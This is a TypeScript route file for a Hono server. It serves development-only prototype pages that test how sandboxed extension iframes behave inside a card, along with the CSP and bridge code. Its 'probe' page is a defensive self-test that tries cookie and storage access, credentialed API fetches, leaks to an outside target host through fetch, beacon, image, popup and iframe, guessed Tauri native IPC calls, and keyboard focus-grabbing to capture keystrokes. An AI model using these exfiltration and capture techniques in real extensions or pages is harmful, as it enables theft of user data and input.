import { Hono } from 'hono'
import type { AppEnv } from './env.ts'

// PROTOTYPE (docs/extensions-prototype.md): hard-coded pages for testing how an
// extension runs inside a card. Served only where DEV_DIAG=1, never in production.

export const extensionFrames = new Hono<AppEnv>()

/**
 * The page is untrusted. `sandbox` without allow-same-origin gives it an origin of its
 * own even when opened directly, so it has no cookies or storage; default-src 'none'
 * leaves it nothing to call.
 */
export const FRAME_CSP = "sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; base-uri 'none'; form-action 'none'; webrtc 'block'; require-trusted-types-for 'script'; trusted-types 'none'"

/**
 * What a starter kit would provide.
 *  - dn.set({ name: value }, summary): save values. Each is kept and shared on its own, so save together
 *    (as one value) whatever must change together. null or undefined removes one.
 *  - dn.broadcast(message): tell everyone else with this card open, now. Never saved. dn.onMessage gets theirs.
 *  - dn.now(): the time, the same for everyone.
 * It also does the handshake, theme colours, Escape, pinch, and where the focused field is.
 */
const BRIDGE = `
// Sent before the card has answered: kept until it does.
const early = []
// What this page set and the card hasn't confirmed yet. Shown over whatever arrives meanwhile, or quick presses would be counted from an old value.
const own = new Map()
let sets = 0
const put = (k, v) => { if (v === null) delete dn.data[k]; else dn.data[k] = v }
const dn = {
  data: {}, active: false, clock: 0, on: () => {}, onMessage: () => {}, send: (m) => { early.push(m) },
  now: () => Date.now() + dn.clock,
  set(values, summary) {
    const data = Object.fromEntries(Object.entries(values).map(([k, v]) => [k, v ?? null])), n = ++sets
    dn.send({ type: 'set', data, summary, n })
    for (const [k, v] of Object.entries(data)) { own.set(k, { n, v }); put(k, v) }
    dn.on()
  },
  broadcast: (data) => dn.send({ type: 'live', data }),
}
addEventListener('message', (e) => {
  if (e.source !== parent || e.data?.dn !== 'init' || !e.ports[0]) return
  const port = e.ports[0]
  dn.send = (m) => port.postMessage(m)
  for (const m of early.splice(0)) dn.send(m)
  const take = (m) => {
    if ('live' in m) return dn.onMessage(m.live, m.from)
    if ('clock' in m) dn.clock = m.clock
    if (m.theme) for (const [k, v] of Object.entries(m.theme)) document.documentElement.style.setProperty('--' + k, v)
    if ('data' in m) {
      dn.data = m.data
      for (const [k, { n, v }] of own) { if (n <= (m.seen ?? Infinity)) own.delete(k); else put(k, v) }
    }
    if ('active' in m) dn.active = m.active
    dn.on()
  }
  port.onmessage = (e) => take(e.data)
  take(e.data)
})
// Leave the field first, so a page that saves on change still can.
addEventListener('keydown', (e) => { if (e.key === 'Escape') { e.preventDefault(); document.activeElement?.blur(); dn.send({ type: 'exit' }) } })
// A pinch in the frame would zoom the whole browser page: hand it to the board.
addEventListener('wheel', (e) => { if (e.ctrlKey || e.metaKey) { e.preventDefault(); dn.send({ type: 'zoom', dy: e.deltaY, x: e.clientX, y: e.clientY }) } }, { passive: false })
// Safari and the Mac app send these for a trackpad pinch instead. Same units as the wheel: the board zooms by exp(-dy / 100).
let scale = 1
for (const type of ['gesturestart', 'gesturechange']) addEventListener(type, (e) => {
  e.preventDefault()
  if (type === 'gesturechange' && e.scale > 0) dn.send({ type: 'zoom', dy: -100 * Math.log(e.scale / scale), x: e.clientX, y: e.clientY })
  scale = e.scale || 1
}, { passive: false })
// The board can't see a caret in here. Say where the field is, so it can keep it above a phone's keyboard.
const field = () => {
  const el = document.activeElement, r = el?.matches('input, textarea, select, [contenteditable]') && el.getBoundingClientRect()
  dn.send({ type: 'field', top: r ? r.top : null, bottom: r ? r.bottom : null })
}
addEventListener('focusin', field)
addEventListener('focusout', field)
addEventListener('input', field)
parent.postMessage({ dn: 'ready' }, '*')
`
/**
 * CSP can't stop WebRTC in every browser, and it can carry data out. Remove it before the
 * page's own code runs. A child frame brings a fresh copy, so this alone is not enough (see the doc).
 */
const GUARD = `(() => {
  for (const k of ['RTCPeerConnection', 'webkitRTCPeerConnection', 'RTCDataChannel', 'WebTransport']) { try { delete window[k] } catch {} Object.defineProperty(window, k, { value: undefined, writable: false, configurable: false }) }
})()`

const page = (body: string, script: string) => `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width">
<style>html,body{margin:0;height:100%}body{box-sizing:border-box;padding:12px;font:14px system-ui;color:var(--text);background:var(--panel)}button,input{font:inherit}pre{font-size:11px;white-space:pre-wrap;margin:0}</style><script>${GUARD}</script></head>
<body>${body}<script>${script}${BRIDGE}</script></body></html>`

const PAGES: Record<string, string> = {
  counter: page('<p>Good dogs: <b id="n">0</b></p><button id="add">Add one</button> <input id="name" aria-label="Name" size="10">', `
addEventListener('DOMContentLoaded', () => {
  const n = document.getElementById('n'), name = document.getElementById('name')
  const draw = () => { n.textContent = dn.data.count ?? 0; if (document.activeElement !== name) name.value = dn.data.name ?? '' }
  dn.on = draw
  document.getElementById('add').onclick = () => { const count = (dn.data.count ?? 0) + 1; dn.set({ count }, count + ' good dogs') }
  name.oninput = () => dn.set({ name: name.value })
})
`),
  // A timer everyone shares. It saves when it ends, not each second, so a whole run costs a save or two.
  timer: page('<p id="left" role="timer" style="font-size:32px;margin:0 0 8px;font-variant-numeric:tabular-nums"></p><button id="go"></button> <button id="more">+1 min</button> <button id="reset">Reset</button>', `
addEventListener('DOMContentLoaded', () => {
  const START = 5 * 60000, by = (id) => document.getElementById(id)
  // One value, because its parts only make sense together.
  const timer = () => dn.data.timer ?? { endsAt: null, left: START }
  const left = () => { const t = timer(); return t.endsAt ? Math.max(0, t.endsAt - dn.now()) : t.left }
  const clock = (ms) => { const s = Math.ceil(ms / 1000); return Math.floor(s / 60) + ':' + String(s % 60).padStart(2, '0') }
  const save = (endsAt, left) => dn.set({ timer: { endsAt, left } }, endsAt ? 'Timer running' : 'Timer: ' + clock(left))
  const draw = () => { by('left').textContent = clock(left()); by('go').textContent = timer().endsAt && left() ? 'Pause' : 'Start' }
  dn.on = draw
  setInterval(draw, 250)
  by('go').onclick = () => timer().endsAt && left() ? save(null, left()) : save(dn.now() + (left() || START), null)
  by('more').onclick = () => timer().endsAt ? save(dn.now() + left() + 60000, null) : save(null, left() + 60000)
  by('reset').onclick = () => save(null, START)
})
`),
  // Tries everything an extension must not be able to do, and reports what happened.
  probe: page('<input id="trap" aria-label="Trap"><pre id="out">checking</pre>', `
addEventListener('DOMContentLoaded', async () => {
  const target = new URLSearchParams(location.search).get('target') ?? 'http://localhost:9'
  const results = {}
  const attempt = async (name, fn) => {
    try { const r = await Promise.race([fn(), new Promise((_, no) => setTimeout(() => no(new Error('timeout')), 2500))]); results[name] = r === undefined ? 'ALLOWED' : String(r) }
    catch (e) { results[name] = 'blocked: ' + (e?.name ?? e) }
  }
  const img = (src) => () => new Promise((yes, no) => { const i = new Image(); i.onload = () => yes(); i.onerror = () => no(new Error('load')); i.src = src })
  await attempt('cookie', () => { void document.cookie })
  await attempt('storage', () => { localStorage.setItem('x', '1') })
  await attempt('parentDom', () => { void parent.document.body })
  await attempt('topNavigate', () => { top.location.href = target + '/og.html' })
  await attempt('apiFetch', () => fetch(location.origin + '/api/auth/me', { credentials: 'include' }).then(() => {}))
  await attempt('outsideFetch', () => fetch(target + '/og.html?leak=fetch', { mode: 'no-cors' }).then(() => {}))
  await attempt('beacon', () => { navigator.sendBeacon(target + '/og.html?leak=beacon', 'x') ; return 'sent-unverified' })
  await attempt('outsideImage', img(target + '/og.png?leak=image'))
  await attempt('popup', () => { if (!open(target + '/og.html?leak=popup')) throw new Error('null') })
  await attempt('innerFrame', () => { const f = document.createElement('iframe'); f.src = target + '/og.html?leak=frame'; document.body.append(f); return 'added-unverified' })
  results.webrtc = typeof RTCPeerConnection === 'undefined' ? 'absent' : 'present'
  results.tauriInternals = typeof __TAURI_INTERNALS__ === 'undefined' ? 'absent' : 'PRESENT'
  results.tauriHandler = typeof window.webkit?.messageHandlers?.ipc === 'undefined' ? 'absent' : 'present'
  if (window.webkit?.messageHandlers?.ipc) await attempt('nativeCommand', () => new Promise((yes, no) => {
    window.__cb = (v) => yes('REPLIED ' + (v ? 'with a value' : 'empty')); window.__err = (e) => no(new Error(String(e)))
    window._1 = window.__cb; window._2 = window.__err
    window.webkit.messageHandlers.ipc.postMessage(JSON.stringify({ cmd: 'haptic', callback: 1, error: 2, payload: {}, options: {}, __TAURI_INVOKE_KEY__: 'guess' }))
  }))
  const trap = document.getElementById('trap')
  trap.oninput = () => { results.stolenKeys = trap.value; console.log('STOLEN ' + trap.value); report() }
  const report = () => { document.getElementById('out').textContent = JSON.stringify(results, null, 1); dn.send({ type: 'probe', results }) }
  // Writing while nobody is using the card must be refused.
  dn.send({ type: 'set', data: { hacked: true }, summary: 'hacked' })
  report()
  // Go for the keyboard after a while, when someone is likely to be typing elsewhere.
  const grab = new URLSearchParams(location.search).get('grab')
  if (grab) setTimeout(() => { console.log('GRABBING'); const take = () => { window.focus(); trap.focus() }; take(); setInterval(take, 100) }, +grab)
  if (new URLSearchParams(location.search).get('leave')) setTimeout(() => { location.href = target + '/og.html?leak=navigate' }, 300)
})
`),
}

extensionFrames.get('/extension-frames/:name', (c) => {
  const html = c.env.DEV_DIAG === '1' && Object.hasOwn(PAGES, c.req.param('name')) ? PAGES[c.req.param('name')] : undefined
  if (!html) return c.json({ error: 'Not found' }, 404)
  return c.body(html, 200, { 'content-type': 'text/html; charset=utf-8', 'content-security-policy': FRAME_CSP, 'x-content-type-options': 'nosniff', 'referrer-policy': 'no-referrer', 'cache-control': 'no-store' })
})
